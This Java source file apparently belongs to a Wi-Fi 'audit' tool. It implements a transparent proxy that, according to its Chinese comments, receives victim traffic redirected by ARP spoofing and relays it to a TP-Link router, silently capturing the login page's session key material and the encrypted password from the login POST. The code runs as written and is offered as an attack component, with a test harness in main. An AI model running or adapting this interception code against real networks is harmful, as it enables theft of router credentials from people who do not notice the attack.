package io.github.wlmosv_png.wpaforge.audit;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;

/**
 * TP-Link 登录捕获代理（透明 HTTP 代理，用于 MITM 中继）。
 *
 * <p>受害者流量经 ARP 欺骗改道到本机后，由本代理**边转发边捕获**：
 * 登录页 GET 的响应体里取会话 key/dict；登录 POST 的表单里取最终密文。
 * 转发到真实目标，原样返回，受害者无感。
 *
 * <p>纯 java.net，不依赖 Android；可在桌面起 {@code main} 做端到端测试。
 */
public final class TpLinkMitmProxy implements Runnable {

    public interface Listener {
        void onLoginPage(String html);
        void onLoginPost(String body);
    }

    private final String targetHost;
    private final int targetPort;
    private final int listenPort;
    private final Listener listener;
    private volatile boolean running = true;
    private ServerSocket server;

    public TpLinkMitmProxy(String targetHost, int targetPort, int listenPort, Listener l) {
        this.targetHost = targetHost;
        this.targetPort = targetPort;
        this.listenPort = listenPort;
        this.listener = l;
    }

    public void start() throws IOException {
        server = new ServerSocket(listenPort);
        Thread t = new Thread(this, "tl-mitm");
        t.setDaemon(true);
        t.start();
    }

    public void stop() {
        running = false;
        try { if (server != null) server.close(); } catch (Exception ignored) {}
    }

    @Override public void run() {
        while (running) {
            try (Socket c = server.accept()) {
                handle(c);
            } catch (Exception e) {
                if (!running) break;
            }
        }
    }

    private void handle(Socket c) throws IOException {
        InputStream cin = c.getInputStream();
        OutputStream cout = c.getOutputStream();

        // 读请求头（到 \r\n\r\n）
        ByteArrayOutputStream headBuf = new ByteArrayOutputStream();
        int last4 = 0;
        while (true) {
            int b = cin.read();
            if (b < 0) return;
            headBuf.write(b);
            last4 = ((last4 << 8) | b) & 0xFFFFFFFF;
            if (last4 == 0x0D0A0D0A) break;
            if (headBuf.size() > 64 * 1024) return;
        }
        byte[] head = headBuf.toByteArray();
        String headStr = new String(head, StandardCharsets.ISO_8859_1);
        String[] lines = headStr.split("\r\n");
        String reqLine = lines.length > 0 ? lines[0] : "";
        String[] rl = reqLine.split(" ");
        String method = rl.length > 0 ? rl[0] : "GET";
        String path = rl.length > 1 ? rl[1] : "/";
        int contentLen = 0;
        for (String ln : lines) {
            String low = ln.toLowerCase();
            if (low.startsWith("content-length:")) {
                try { contentLen = Integer.parseInt(ln.substring(15).trim()); } catch (Exception ignored) {}
            }
        }
        byte[] body = new byte[0];
        if (contentLen > 0) {
            body = new byte[contentLen];
            int off = 0;
            while (off < contentLen) {
                int n = cin.read(body, off, contentLen - off);
                if (n < 0) break;
                off += n;
            }
            if (off < contentLen) { byte[] b2 = new byte[off]; System.arraycopy(body, 0, b2, 0, off); body = b2; }
        }

        // 捕获 POST 里的密文
        if ("POST".equalsIgnoreCase(method) && listener != null) {
            listener.onLoginPost(new String(body, StandardCharsets.UTF_8));
        }

        // 转发到真实目标
        try (Socket t = new Socket(targetHost, targetPort)) {
            OutputStream to = t.getOutputStream();
            to.write(head);
            if (body.length > 0) to.write(body);
            to.flush();
            InputStream ti = t.getInputStream();
            ByteArrayOutputStream resp = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = ti.read(buf)) > 0) {
                resp.write(buf, 0, n);
                // 简单起见读完（Connection: close 场景）
                if (resp.size() > 2 * 1024 * 1024) break;
            }
            byte[] rb = resp.toByteArray();
            // 捕获登录页
            if ("GET".equalsIgnoreCase(method) && listener != null) {
                String bodyStr = extractHttpBody(rb);
                listener.onLoginPage(bodyStr);
            }
            cout.write(rb);
            cout.flush();
        }
    }

    private static String extractHttpBody(byte[] resp) {
        String s = new String(resp, StandardCharsets.ISO_8859_1);
        int i = s.indexOf("\r\n\r\n");
        return i >= 0 ? s.substring(i + 4) : s;
    }

    // 桌面端到端测试（带 mock 目标）
    public static void main(String[] a) throws Exception {
        final String[] page = new String[1];
        final String[] post = new String[1];
        TpLinkMitmProxy p = new TpLinkMitmProxy(a[0], Integer.parseInt(a[1]), Integer.parseInt(a[2]),
                new Listener() {
                    public void onLoginPage(String html) { page[0] = html; }
                    public void onLoginPost(String body) { post[0] = body; }
                });
        p.start();
        System.out.println("proxy up on " + a[2] + " -> " + a[0] + ":" + a[1]);
        Thread.sleep(60000);
    }
}